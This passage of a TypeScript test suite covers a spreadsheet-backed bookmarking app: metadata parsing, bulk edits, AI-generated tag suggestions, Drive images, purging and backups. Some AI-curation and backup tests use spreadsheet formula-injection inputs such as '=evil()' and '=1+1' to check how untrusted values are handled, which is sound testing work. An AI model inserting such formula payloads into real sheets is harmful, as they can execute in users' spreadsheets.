  assert.notEqual(removed.links[0].deleted_at, "");
});

test("JavaScriptで描画するページでも、埋め込みデータから画像を探す", () => {
  const env = createEnv();
  const spa = `<html><head><title>About</title><script>window.__DATA__={"logo":"https:\/\/cdn.example\/assets\/logo.png","hero":"https:\/\/cdn.example\/projects\/abc\/hero-photo.jpg?w=1200","ad":"https:\/\/securepubads.g.doubleclick.net\/x.jpg"}</script></head><body><div id="app"></div></body></html>`;
  assert.equal(plain(env.ctx.parseMeta_(spa, "https://studio.example/design/about")).image_url, "https://cdn.example/projects/abc/hero-photo.jpg?w=1200");
  const bg = `<body><div style="background-image:url('/img/cover.webp')"></div></body>`;
  assert.equal(plain(env.ctx.parseMeta_(bg, "https://a.example/x")).image_url, "https://a.example/img/cover.webp");
});

test("画像が見つからないページはスクリーンショットのURLを使う。オフにもできる", () => {
  const env = ready();
  env.pages.set("https://example.com/noimg?utm_source=x", { code: 200, body: "<html><head><title>No image</title></head><body>text</body></html>" });
  const { item } = env.call("items.create", url("noimg"));
  const res = env.call("items.fetchMeta", { id: item.id });
  assert.equal(res.item.image_url, "https://s.wordpress.com/mshots/v1/" + encodeURIComponent("https://example.com/noimg?utm_source=x") + "?w=1200&h=900");
  env.props.set("SCREENSHOT_SERVICE", "off");
  env.pages.set("https://example.com/noimg2?utm_source=x", { code: 403 });
  const b = env.call("items.create", url("noimg2")).item;
  assert.equal(env.call("items.fetchMeta", { id: b.id }).item.image_url, "");
});

test("一括操作: タグの追加・コレクション追加と除外・削除", () => {
  const env = ready();
  const items = ["b1", "b2", "b3"].map((p) => env.call("items.create", url(p)).item);
  env.call("items.setTags", { id: items[0].id, tags: ["keep"] });
  const c = env.call("collections.create", { name: "Bulk" }).collection;
  const ids = items.map((i) => i.id);
  assert.equal(env.call("items.bulk", { ids, add_tags: ["New", "keep"], add_to_collection: c.id }).count, 3);
  let all = env.call("sync.pull", {});
  const live = (rows: any[]) => rows.filter((r) => r.deleted_at === "");
  assert.equal(live(all.tables.item_tags).filter((l: any) => l.item_id === items[0].id).length, 2);
  assert.equal(live(all.tables.item_tags).filter((l: any) => l.item_id === items[1].id).length, 2);
  assert.equal(live(all.tables.tags).length, 2);
  assert.equal(live(all.tables.collection_items).length, 3);
  env.call("items.bulk", { ids: [ids[0]], remove_from_collection: c.id });
  env.call("items.bulk", { ids: [ids[1], ids[2]], delete: true });
  all = env.call("sync.pull", {});
  assert.equal(live(all.tables.items).length, 1);
  assert.equal(live(all.tables.collection_items).filter((l: any) => l.item_id === ids[0]).length, 0);
  assert.equal(code(() => env.call("items.bulk", { ids: [] })), "INVALID");
  assert.equal(code(() => env.call("items.bulk", { ids: ["missing"], delete: true })), "NOT_FOUND");
});

test("整理シート: 列の並びが違っても動き、コレクションも反映する", () => {
  const env = ready();
  // 旧版のシート（apply が途中にあり、コレクション列が右端に追加された状態）を再現する。
  const sheet = env.ss.getSheetByName("curation")!;
  sheet.data[0] = ["item_id", "title", "url", "domain", "content_type", "excerpt", "saved_at", "tags", "new_tags", "summary", "note", "apply", "collections", "new_collections"];
  const a = env.call("items.create", { ...url("cc1"), title: "A" }).item;
  const existing = env.call("collections.create", { name: "Architecture" }).collection;
  env.call("collections.addItems", { collection_id: existing.id, item_ids: [a.id] });
  env.ctx.curationRefresh_(env.ctx.database_(), env.user);
  const header = sheet.data[0] as string[];
  const col = (n: string) => header.indexOf(n);
  const row = sheet.data.find((r) => r[col("item_id")] === a.id)!;
  assert.equal(row[col("collections")], "Architecture");
  assert.equal(row[col("apply")], false);
  row[col("new_collections")] = "architecture, Ideas";
  row[col("apply")] = true;
  const preview = plain(env.ctx.curationApply_(env.ctx.database_(), env.user, true));
  assert.deepEqual([preview.rows, preview.collectionChanges, preview.tagChanges], [1, 1, 0]);
  env.ctx.menuCurationApply();
  const all = env.call("sync.pull", {});
  const names = all.tables.collections.filter((c: any) => c.deleted_at === "").map((c: any) => c.name).sort();
  assert.deepEqual(names, ["Architecture", "Ideas"]);
  assert.equal(all.tables.collection_items.filter((l: any) => l.item_id === a.id && l.deleted_at === "").length, 2);
  assert.equal(row[col("apply")], false);
  row[col("new_collections")] = "";
  row[col("collections")] = "Architecture, Ideas";
  row[col("apply")] = true;
  env.ctx.menuCurationApply();
  assert.equal(env.call("sync.pull", {}).tables.collection_items.filter((l: any) => l.deleted_at === "").length, 0);
});

function aiReply(items: unknown, usage = { promptTokenCount: 1000, candidatesTokenCount: 200 }) {
  return { code: 200, body: { candidates: [{ content: { parts: [{ text: JSON.stringify(items) }] } }], usageMetadata: usage } };
}

test("AIで整理: 見積もり、提案の書き込み、費用の記録。反映するまでデータは変わらない", () => {
  const env = ready();
  const a = env.call("items.create", { ...url("ai1"), title: "Concrete libraries" }).item;
  const b = env.call("items.create", { ...url("ai2"), title: "Type specimen", tags: ["typography"] }).item;
  env.call("items.update", { id: b.id, version: b.version, patch: { summary: "済み" } });
  const est = plain(env.ctx.aiEstimate_(env.ctx.database_(), env.user));
  assert.equal(est.count, 1);
  assert.equal(est.model, "gemini-3.1-flash-lite");
  assert.ok(est.costJpy > 0 && est.costJpy < 1 && est.withinLimit);

  let prompt = "";
  env.ai.handler = (body) => {
    prompt = body.contents[0].parts[0].text;
    return aiReply([{ id: a.id, tags: ["Architecture", "typography", "=evil()", ""], summary: "図書館建築の <b>調査</b>。" }, { id: "unknown", tags: ["x"], summary: "y" }]);
  };
  const out = plain(env.ctx.aiCurate_(env.ctx.database_(), env.user, "key", Date.now() + 60000));
  assert.equal(out.done, 1);
  assert.ok(prompt.includes("typography") && prompt.includes("Concrete libraries"));
  const expectedCost = (1000 / 1e6 * 0.25 + 200 / 1e6 * 1.5) * 155;
  assert.ok(Math.abs(out.costJpy - expectedCost) < 1e-9);

  const sheet = env.ss.getSheetByName("curation")!;
  const header = sheet.data[0] as string[];
  const col = (n: string) => header.indexOf(n);
  const row = sheet.data.find((r) => r[col("item_id")] === a.id)!;
  assert.equal(row[col("new_tags")], "Architecture, typography, =evil()");
  assert.equal(row[col("summary")], "図書館建築の 調査 。");
  assert.equal(row[col("apply")], true);
  assert.equal(sheet.data.find((r) => r[col("item_id")] === b.id)![col("apply")], false);
  assert.equal(env.call("sync.pull", {}).tables.items.find((i: any) => i.id === a.id).summary, "");

  const meta = env.ss.getSheetByName("_meta")!.data;
  const spent = Number(meta.find((r) => String(r[0]).startsWith("ai_spent_jpy_"))![1]);
  assert.ok(Math.abs(spent - expectedCost) < 1e-3);
  env.ctx.menuCurationApply();
  assert.equal(env.call("sync.pull", {}).tables.items.find((i: any) => i.id === a.id).summary, "図書館建築の 調査 。");
});

test("AIで整理: 月の上限を超える場合は呼び出さない。APIエラーは理由を返す", () => {
  const env = ready();
  env.call("items.create", { ...url("lim1"), title: "A" });
  const meta = env.ss.getSheetByName("_meta")!;
  meta.data.find((r) => r[0] === "ai_monthly_limit_jpy")![1] = "0";
  env.ai.handler = () => aiReply([]);
  assert.equal(plain(env.ctx.aiEstimate_(env.ctx.database_(), env.user)).withinLimit, false);
  const out = plain(env.ctx.aiCurate_(env.ctx.database_(), env.user, "key", Date.now() + 60000));
  assert.equal(env.ai.calls, 0);
  assert.match(out.stopped, /上限額/);
  meta.data.find((r) => r[0] === "ai_monthly_limit_jpy")![1] = "300";
  env.ai.handler = () => ({ code: 429, body: { error: { message: "quota exceeded" } } });
  assert.equal(code(() => env.ctx.aiCurate_(env.ctx.database_(), env.user, "key", Date.now() + 60000)), "AI_FAILED");
  env.props.delete("AI_API_KEY");
  env.ctx.menuAiCurate();
  assert.match(env.alerts.at(-1)!, /APIキーが未設定/);
});

test("AIで整理（アプリ）: バッチごとに提案を返し、選んだものだけ反映する。同じアイテムは繰り返さない", () => {
  const env = ready();
  env.props.set("AI_API_KEY", "key");
  const a = env.call("items.create", { ...url("app1"), title: "Concrete libraries" }).item;
  const b = env.call("items.create", { ...url("app2"), title: "Type specimen", tags: ["typography"] }).item;
  env.call("items.update", { id: b.id, version: b.version, patch: { summary: "済み" } });
  const est = env.call("ai.estimate", {});
  assert.equal(est.count, 1);
  assert.equal(est.hasKey, true);

  env.ai.handler = () => aiReply([{ id: a.id, tags: ["Architecture", "typography"], summary: "図書館建築の調査。" }]);
  const first = env.call("ai.curate", { exclude: [] });
  assert.deepEqual(first.processed, [a.id]);
  assert.equal(first.suggestions.length, 1);
  assert.equal(first.remaining, 0);
  assert.equal(env.call("sync.pull", {}).tables.items.find((i: any) => i.id === a.id).summary, "");

  const again = env.call("ai.curate", { exclude: first.processed });
  assert.equal(again.processed.length, 0);
  assert.equal(env.ai.calls, 1);

  env.call("ai.apply", { suggestions: [{ id: a.id, tags: ["Architecture", "typography", "=evil()"], summary: "図書館建築の調査。" }] });
  const synced = env.call("sync.pull", {});
  const applied = synced.tables.items.find((i: any) => i.id === a.id);
  assert.equal(applied.summary, "図書館建築の調査。");
  const names = synced.tables.tags.filter((t: any) => t.deleted_at === "").map((t: any) => t.name);
  assert.ok(names.includes("Architecture") && names.includes("typography"));
});

test("AIで整理（アプリ）: APIキーがなければ呼ばず、理由を返す", () => {
  const env = ready();
  env.call("items.create", { ...url("app3"), title: "A" });
  env.props.delete("AI_API_KEY");
  assert.equal(env.call("ai.estimate", {}).hasKey, false);
  assert.equal(code(() => env.call("ai.curate", { exclude: [] })), "AI_NOT_CONFIGURED");
  assert.equal(env.ai.calls, 0);
});

test("手動の画像: 保存して公開し、自動取得では上書きしない。前の画像は捨てる。共有できなければ保存しない", () => {
  const env = ready();
  env.pages.set("https://example.com/img1?utm_source=x", { code: 200, body: PAGE });
  const { item } = env.call("items.create", url("img1"));
  const data = Buffer.from("jpeg-bytes").toString("base64");
  const first = env.call("items.setImage", { id: item.id, mime: "image/jpeg", data }).item;
  assert.match(first.image_url, /^https:\/\/drive\.google\.com\/thumbnail\?id=.+&sz=w1200$/);
  const firstId = first.image_url.slice("https://drive.google.com/thumbnail?id=".length).split("&")[0];
  assert.equal(env.drive.files.get(firstId)!.shared, true);

  env.call("items.fetchMeta", { id: item.id });
  assert.equal(env.call("sync.pull", {}).tables.items.find((i: any) => i.id === item.id).image_url, first.image_url);

  const second = env.call("items.setImage", { id: item.id, mime: "image/png", data }).item;
  assert.notEqual(second.image_url, first.image_url);
  assert.equal(env.drive.files.get(firstId)!.trashed, true);

  assert.equal(code(() => env.call("items.setImage", { id: item.id, mime: "image/gif", data })), "INVALID");
  env.drive.denySharing = true;
  assert.equal(code(() => env.call("items.setImage", { id: item.id, mime: "image/jpeg", data })), "SHARE_FAILED");
  assert.equal([...env.drive.files.values()].filter((f) => !f.trashed).length, 1);
  env.drive.denySharing = false;
  env.drive.denyAccess = true;
  assert.equal(code(() => env.call("items.setImage", { id: item.id, mime: "image/jpeg", data })), "DRIVE_DENIED");
});

test("保守: 30日を過ぎたゴミ箱を消し、関連行も消す。新しい削除は残す", () => {
  const env = ready();
  const keep = env.call("items.create", { ...url("p-keep"), tags: ["t"] }).item;
  const old = env.call("items.create", { ...url("p-old"), tags: ["t", "gone"] }).item;
  const recent = env.call("items.create", url("p-recent")).item;
  const c = env.call("collections.create", { name: "C" }).collection;
  env.call("collections.addItems", { collection_id: c.id, item_ids: [keep.id, old.id] });
  env.call("items.delete", { id: old.id });
  env.call("items.delete", { id: recent.id });
  const items = env.ss.getSheetByName("items")!;
  const h = items.data[0] as string[];
  items.data.find((r) => r[h.indexOf("id")] === old.id)![h.indexOf("deleted_at")] = new Date(Date.now() - 31 * 86400000).toISOString();

  env.ctx.dailyMaintenance();
  const all = env.call("sync.pull", {});
  assert.deepEqual(all.tables.items.map((i: any) => i.id).sort(), [keep.id, recent.id].sort());
  assert.ok(all.tables.item_tags.every((l: any) => l.item_id !== old.id));
  assert.ok(all.tables.collection_items.every((l: any) => l.item_id !== old.id));
  assert.ok(all.tables.captures.every((x: any) => x.item_id !== old.id));
  assert.equal(all.tables.item_tags.filter((l: any) => l.item_id === keep.id).length, 1);
  // 消したあとも通常の操作が続けられる（行番号がずれていない）
  env.call("items.update", { id: keep.id, version: all.tables.items.find((i: any) => i.id === keep.id).version, patch: { user_note: "after purge" } });
  assert.equal(env.call("sync.pull", {}).tables.items.find((i: any) => i.id === keep.id).user_note, "after purge");
  assert.equal(env.call("items.create", url("p-new")).duplicate, false);
  assert.equal(env.call("sync.pull", {}).tables.items.length, 3);
});

test("バックアップ: 曜日ごとのファイルを作り、次回は同じファイルを上書きする", () => {
  const env = ready();
  env.call("items.create", { ...url("bk1"), title: "=1+1" });
  const before = registry.size;
  const now = new Date("2026-11-16T19:00:00Z");
  const first = plain(env.ctx.backup_(env.ss, env.ctx.database_(), now));
  assert.equal(first.monthly, true);
  assert.equal(registry.size, before + 2);
  env.call("items.create", url("bk2"));
  const second = plain(env.ctx.backup_(env.ss, env.ctx.database_(), now));
  assert.equal(second.monthly, false);
  assert.equal(registry.size, before + 2);
  const meta = env.ss.getSheetByName("_meta")!.data;
  const id = String(meta.find((r) => String(r[0]) === `backup_id_${first.day.toLowerCase()}`)![1]);
  const copy = registry.get(id)!;
  assert.equal(copy.getSheetByName("items")!.getLastRow(), 3);
  assert.ok(copy.getSheetByName("items")!.data.some((r) => r.includes("=1+1")));
  assert.ok(meta.some((r) => r[0] === "last_backup_at"));
});
